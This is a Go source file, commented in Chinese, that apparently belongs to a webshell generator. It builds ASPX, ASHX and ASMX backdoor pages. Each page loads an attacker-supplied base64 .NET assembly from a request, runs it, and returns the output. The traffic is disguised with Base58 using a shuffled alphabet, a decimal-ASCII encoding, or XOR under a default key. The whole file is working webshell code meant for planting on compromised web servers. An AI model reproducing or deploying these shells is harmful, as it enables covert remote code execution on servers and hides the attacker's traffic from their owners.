package generator

import (
	"fmt"
)

// dotnetEvalShell 返回 .NET 的 EVAL 壳：预编译下发的无参 body 容器
// （整段 base64 ASEX+DLL），目标端零编译；这是 .NET 唯一的执行器池入口。
func dotnetEvalShell(lang Lang) (string, error) {
	switch lang {
	case LangASPX:
		return aspxBodyShell()
	case LangASHX:
		return ashxBodyShell()
	case LangASMX:
		return asmxBodyShell()
	default:
		return "", fmt.Errorf("EVAL 不支持 .NET 语言: %s", lang)
	}
}

// dotnetStaticShell 生成 .NET 的静态外层编码壳：
// 请求 p 先外层解码回 ASEX hex 装甲，再交给 Ae；响应反向编码。
func dotnetStaticShell(lang Lang, enc Encrypt, xorPassword string) (string, error) {
	switch enc {
	case EncNoneEval, EncEval:
		return dotnetEvalShell(lang)
	}
	helpers, decodeFn, encodeFn, err := dotnetOuterCodec(enc, xorPassword)
	if err != nil {
		return "", err
	}
	switch lang {
	case LangASPX:
		return aspxStaticShell(helpers, decodeFn, encodeFn), nil
	case LangASHX:
		return ashxStaticShell(helpers, decodeFn, encodeFn), nil
	case LangASMX:
		return asmxStaticShell(helpers, decodeFn, encodeFn), nil
	default:
		return "", fmt.Errorf("%s 不支持静态外层编码: %s", lang, encDisplay[enc])
	}
}

func dotnetOuterCodec(enc Encrypt, xorPassword string) (helpers, decodeFn, encodeFn string, err error) {
	switch enc {
	case EncBase58:
		return dotnetBase58Helpers, "B58D", "B58E", nil
	case EncAscii:
		return dotnetAsciiHelpers, "AscD", "AscE", nil
	case EncXOR:
		if xorPassword == "" {
			xorPassword = "Aspartame"
		}
		return dotnetXorHelpers(xorKeyB64(xorPassword)), "XorD", "XorE", nil
	default:
		return "", "", "", fmt.Errorf(".NET 不支持的静态外层编码: %s", encDisplay[enc])
	}
}

// dotnetBase58Helpers 与服务端 PHP/JSP 的 Base58 完全一致：
// 打乱字符集 + 64 字节分块 + '*' 分隔 + '0' 前导零标记。
const dotnetBase58Helpers = `const string B58C="3eiE7KmRzY1Q5soUfA9vNpXGjW2wcL8haTbJ6rHPSuCxZyV4dFBnkDtqMg";
static string B58D(string s){
List<byte> o=new List<byte>();
foreach(string g in s.Split('*')){
int z=0;while(z<g.Length&&g[z]=='0')z++;
List<byte> v=new List<byte>();
for(int i=z;i<g.Length;i++){
int p=B58C.IndexOf(g[i]);if(p<0)continue;
int carry=p;
for(int j=v.Count-1;j>=0;j--){int t=(v[j]&255)*58+carry;v[j]=(byte)(t&255);carry=t>>8;}
while(carry>0){v.Insert(0,(byte)(carry&255));carry>>=8;}
}
for(int i=0;i<z;i++)o.Add(0);
o.AddRange(v);
}
return Encoding.UTF8.GetString(o.ToArray());
}
static string B58E(string s){
byte[] b=Encoding.UTF8.GetBytes(s);
StringBuilder o=new StringBuilder();
for(int i=0;i<b.Length;i+=64){
int end=Math.Min(i+64,b.Length),z=0;
while(i+z<end&&b[i+z]==0)z++;
List<byte> v=new List<byte>();
for(int j=i;j<end;j++){
int carry=b[j];
for(int k=v.Count-1;k>=0;k--){int t=(v[k]&255)*256+carry;v[k]=(byte)(t&255);carry=t>>8;}
while(carry>0){v.Insert(0,(byte)(carry&255));carry>>=8;}
}
List<int> d=new List<int>();
while(v.Count>0){
int rem=0;
for(int k=0;k<v.Count;k++){int cur=(v[k]&255)+rem*256;v[k]=(byte)(cur/58);rem=cur%58;}
while(v.Count>0&&v[0]==0)v.RemoveAt(0);
d.Add(rem);
}
if(o.Length>0)o.Append('*');
for(int t=0;t<z;t++)o.Append('0');
for(int k=d.Count-1;k>=0;k--)o.Append(B58C[d[k]]);
}
return o.ToString();
}`

const dotnetAsciiHelpers = `static string AscD(string s){
StringBuilder o=new StringBuilder();
for(int i=0;i+2<s.Length;i+=3){
int v=(s[i]-'0')*100+(s[i+1]-'0')*10+(s[i+2]-'0');
if(v>=0&&v<256)o.Append((char)v);
}
return o.ToString();
}
static string AscE(string s){
byte[] b=Encoding.UTF8.GetBytes(s);
StringBuilder o=new StringBuilder(b.Length*3);
foreach(byte x in b)o.Append(x.ToString().PadLeft(3,'0'));
return o.ToString();
}`

func dotnetXorHelpers(keyB64 string) string {
	return `static readonly byte[] XorK=Convert.FromBase64String("` + keyB64 + `");
static string XorD(string s){
byte[] b=Convert.FromBase64String(s);
for(int i=0;i<b.Length;i++)b[i]=(byte)(b[i]^XorK[i%XorK.Length]);
return Encoding.UTF8.GetString(b);
}
static string XorE(string s){
byte[] b=Encoding.UTF8.GetBytes(s);
for(int i=0;i<b.Length;i++)b[i]=(byte)(b[i]^XorK[i%XorK.Length]);
return Convert.ToBase64String(b);
}`
}

func aspxStaticShell(helpers, decodeFn, encodeFn string) string {
	return `<%@ Page Language="C#" EnableViewState="false" %>
<%@ Import Namespace="System" %><%@ Import Namespace="System.Reflection" %>
<%@ Import Namespace="System.Text" %><%@ Import Namespace="System.Collections.Generic" %>
<script runat="server">
` + helpers + `
protected void Page_Load(object s,EventArgs e){
try{
string k=Request.Form["e"],p=Request.Form["p"];
byte[] d=Convert.FromBase64String(k.Substring(2));
p=` + decodeFn + `(p);
Assembly a=Assembly.Load(d);
object o=Activator.CreateInstance(a.GetType("Ae"),new object[]{p,System.IO.Path.GetDirectoryName(Request.PhysicalPath),a});
string r=(string)a.GetType("Ae").GetMethod("Run").Invoke(o,null);
Response.Write(` + encodeFn + `(r));
}catch(Exception ex){Response.StatusCode=500;}
}
</script>
`
}

func ashxStaticShell(helpers, decodeFn, encodeFn string) string {
	return `<%@ WebHandler Language="C#" Class="Hs" %>
using System;
using System.Web;
using System.Reflection;
using System.Text;
using System.Collections.Generic;
public class Hs:IHttpHandler{
` + helpers + `
public bool IsReusable{get{return false;}}
public void ProcessRequest(HttpContext c){
try{
string k=c.Request.Form["e"],p=c.Request.Form["p"];
byte[] d=Convert.FromBase64String(k.Substring(2));
p=` + decodeFn + `(p);
Assembly a=Assembly.Load(d);
object o=Activator.CreateInstance(a.GetType("Ae"),new object[]{p,System.IO.Path.GetDirectoryName(c.Request.PhysicalPath),a});
string r=(string)a.GetType("Ae").GetMethod("Run").Invoke(o,null);
c.Response.Write(` + encodeFn + `(r));
}catch(Exception ex){c.Response.StatusCode=500;}
}
}
`
}

func asmxStaticShell(helpers, decodeFn, encodeFn string) string {
	return `<%@ WebService Language="C#" Class="Ws" %>
using System;
using System.Web;
using System.Web.Services;
using System.Reflection;
using System.Text;
using System.Collections.Generic;
[WebService(Namespace="http://tempuri.org/")]
[WebServiceBinding(ConformsTo=WsiProfiles.BasicProfile1_1)]
public class Ws : WebService {
` + helpers + `
[WebMethod]
public void Run(string pass){
try{
string[] q=pass.Split('|');
byte[] d=Convert.FromBase64String(q[0].Substring(2));
string p=` + decodeFn + `(q[1]);
Assembly a=Assembly.Load(d);
object o=Activator.CreateInstance(a.GetType("Ae"),new object[]{p,System.IO.Path.GetDirectoryName(HttpContext.Current.Request.PhysicalPath),a});
string r=(string)a.GetType("Ae").GetMethod("Run").Invoke(o,null);
HttpContext.Current.Response.Write(` + encodeFn + `(r));
}catch(Exception ex){HttpContext.Current.Response.Write("ERR:"+ex.Message);}
}
}
`
}
